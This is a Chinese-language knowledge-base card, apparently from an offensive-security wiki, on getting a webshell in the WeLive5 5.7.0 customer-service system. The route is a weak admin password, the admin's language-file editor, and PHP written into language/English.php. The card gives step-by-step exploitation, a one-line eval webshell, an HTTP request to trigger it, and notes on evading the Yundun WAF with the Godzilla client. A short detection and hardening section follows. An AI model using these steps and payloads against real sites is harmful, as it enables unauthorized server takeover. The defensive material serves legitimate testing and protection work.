---
id: web-php-rce-welive-language-file-editor-webshell
title: WeLive5 客服系统后台语言文件编辑器写 PHP 代码 getshell
type: scenario
domain: web
path: web/php/rce
technique: welive-language-file-editor-webshell
tags:
- php
- webshell
- welive
- cms
- backend
- file-editor
- weak-password
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V942
  verified_at: '2026-11-18T01:57:20+08:00'
  notes: 已对照原文全文与图 05-13 核对：WeLive5 免费版 5.7.0（页脚与后台均可见）、默认后台 ./admin/ 与移动端 ./app/（官方文档截图）、admin:123456 弱口令登录、系统→语言管理编辑 language/English.php 写入哥斯拉兼容混淆 shell、哥斯拉连接后 phpinfo 显示 CurrentDir 为站点 language 目录，链成立；云盾拦截一句话并封 IP 的边界与原文一致。关联卡（joomla 模板/语言包、CMSEasy 语言管理、godzilla php7-gc-bypass）均存在。原文未声明受影响版本区间（5.7.0 为目标环境版本），不填 affected_versions；PoC 未在本机执行。
url: /docs/web/php/rce/web-php-rce-welive-language-file-editor-webshell/
draft: false
kb_aliases:
- WeLive 语言文件 getshell
- WeLive 客服系统 后台 getshell
- WeLive 5.7.0 漏洞
- 语言管理编辑 PHP 写马
- 客服系统后台编辑器 RCE
---

## 一句话结论

WeLive 客服系统（文中为免费版 5.7.0）的后台默认入口为 `/admin/`（官方文档同时给出移动端 `/app/`）；攻击者用弱口令 `admin/123456` 登录后台后，「系统 → 语言管理」把 Web 根下 `language/*.php` 当作可编辑源码暴露出来，把 PHP 代码写入 `English.php` 并直接访问 `/language/English.php` 即可执行（文中写入哥斯拉兼容 shell 后用哥斯拉连接成功，phpinfo 的 CurrentDir 正是 `language` 目录）。面向外网的明文一句话请求会被云盾 WAF 拦截并封 IP，改用带编码器的管理端可继续利用。

## 原理

- **语言文件即 PHP 程序**：WeLive 的多语言界面由 `language/Chinese.php`、`language/English.php` 等 PHP 文件承载，后台「语言管理 → 语言文件列表 → 编辑文件」直接把文件内容作为可编辑文本交给管理员（编辑页明确提示"语言文件为 PHP 程序文件，请使用正确的标点符号"）。这是管理员合法功能，并非未授权漏洞。
- **文件可被 Web 直接访问**：语言文件位于站点根目录下的 `language/`，URL 形如 `http://target/language/English.php`，Web 服务器按 `.php` 解析；只要后台编辑器能保存任意 PHP 代码，访问该 URL 就等于执行代码，形成"后台功能 → 任意代码写入 → RCE"。
- **入口与口令**：后台默认路径来自 WeLive 官方安装文档（客服电脑端 `./admin/`、移动端 `./app/`），可直接探测；文中管理员口令为弱口令 `admin/123456`（属目标运维弱口令，不是产品内置默认口令），登录后即拥有语言编辑权限。
- **执行证据**：文中在 `English.php` 中写入的是一段混淆 PHP 代码（base64/异或解码、从 `$_POST` 取参、`eval`），与哥斯拉 PHP shell 的形态一致；随后哥斯拉连接成功，组件 phpinfo 显示 `PHP_VERSION 5.6.40`、`CurrentDir /www/wwwroot/<目标IP>/language`，说明落地的可执行文件就在 language 目录，代码执行链成立。
- **WAF 与文件落地是两个层面**：简单一句话的外网请求触发云盾拦截、源 IP 被封，但已经写入的 PHP 文件仍在服务器上；换用哥斯拉（编码 + 禁用函数绕过）后继续控制，说明文件落地后流量层仍有对抗空间。
- **边界**：需要先获得后台管理员口令；若 `language/` 被禁止直接访问或 Web 进程对该目录无写权限，则需换其他落地/执行点；现代 WAF 也可能直接拦截对语言目录 POST 的 webshell 流量。

## 触发条件

- 目标部署 WeLive 客服系统（文中免费版 5.7.0），后台入口可达（默认 `/admin/`，或经改动后被枚举/泄露）。
- 获得管理员凭证（文中为弱口令 `admin/123456`）。
- `language/` 目录下的 `.php` 文件可被 Web 直接请求并解析，且 Web 进程对语言文件可写（后台编辑功能可用）。
- 后续若使用管理端（哥斯拉/蚁剑），需要对应编码/载荷能在目标 PHP 版本运行。

## 利用步骤

1. 识别 WeLive 客服系统：页面引用 `welive.js`/`welive_ol.js`、独立客服链接 `kefu.php?a=...`，或直接访问 `/admin/` 看到 WeLive 登录页。
2. 用弱口令或泄露凭证登录后台（文中 `admin/123456`），进入「系统 → 语言管理」。
3. 在语言文件列表中选择 `Chinese.php`/`English.php`，点「编辑文件」。
4. 将 PHP 代码（一句话或哥斯拉兼容 shell）写入语言文件并保存。
5. 访问 `http://<target>/language/English.php` 触发执行；若明文一句话流量被 WAF 拦截/封 IP，改用哥斯拉等带编码器的客户端连接该文件。
6. 拿到代码执行后按需进行后续操作（文中用哥斯拉确认 phpinfo 与命令执行能力）。

## PoC

后台操作路径（文中截图确认）：

```text
GET  http://<target>/admin/            -> WeLive 登录页
POST 登录（文中弱口令 admin:123456）   -> 进入 WeLive 管理中心
系统 -> 语言管理 -> 语言文件列表 -> English.php -> 编辑文件
在编辑器中写入 PHP 代码 -> 保存
GET/POST http://<target>/language/English.php
```

最小验证代码（写入语言文件）：

```php
<?php @eval($_POST['x']); ?>
```

```http
POST /language/English.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

x=phpinfo();
```

文中实际写入的是哥斯拉兼容的混淆 PHP shell，随后用哥斯拉连接成功；简单一句话的外网请求被云盾拦截并封 IP。

## 变体与关联

- 同型"后台语言/模板编辑写 PHP"手法（不同产品）：[[web-php-rce-joomla-admin-template-editor-webshell]]（Joomla 模板编辑器）、[[web-php-rce-joomla-language-pack-zip-webshell]]（Joomla 语言包 ZIP）、[[web-php-rce-cmseasy-language-admin-add-action-array-injection]]（CMSEasy 语言管理）。
- 本文后续的哥斯拉绕过 disable_functions/open_basedir 与 php7-gc-bypass 用法已有系统化卡片：[[web-php-rce-godzilla-php7-gc-bypass-disable-functions]]。
- 边界：需要后台权限；若语言目录禁止解析或写入，或后台改动默认路径且无法获取，则本链不成立。

## 检测与防御

- 检测：WeLive 后台登录失败/弱口令爆破告警；`language/*.php` 文件内容与时间戳变更监控；对 `/language/*.php` 的异常 POST（含 `eval`、编码 payload）告警；后台审计日志中的"编辑语言文件/保存设置"操作。
- 防御：后台强口令并限制访问来源（IP 白名单、二次认证）；`language/` 目录禁止执行 PHP（如 nginx `location ^~ /language/ { ... }` 拒绝 php 解析）或将语言文件移出 Web 根；Web 目录只读与文件完整性监控；WAF 覆盖已知 webshell 请求特征。
- 处置：发现 `language/*.php` 被写入可疑代码时按入侵事件处理，排查同目录其他文件、站点配置中的数据库凭证泄露与横向移动痕迹。
